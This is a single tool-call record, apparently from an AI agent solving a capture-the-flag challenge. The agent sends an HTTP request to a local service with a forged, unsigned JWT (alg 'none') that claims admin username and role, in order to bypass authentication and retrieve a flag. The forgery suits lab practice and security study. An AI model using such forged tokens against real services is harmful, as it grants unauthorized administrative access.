# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, 若username:admin+role:admin触发flag返回则200含flag；否则切换候选路径探测","directly_call_identifier":"gettheflag_username_admin","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6ImFkbWluIiwicm9sZSI6ImFkbWluIn0.","https":"auto","method":"GET","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:5003/gettheflag"},"next_movements":[{"content":"使用admin token访问/gettheflag获取flag","id":"access_gettheflag","op":"doing"}]}
```

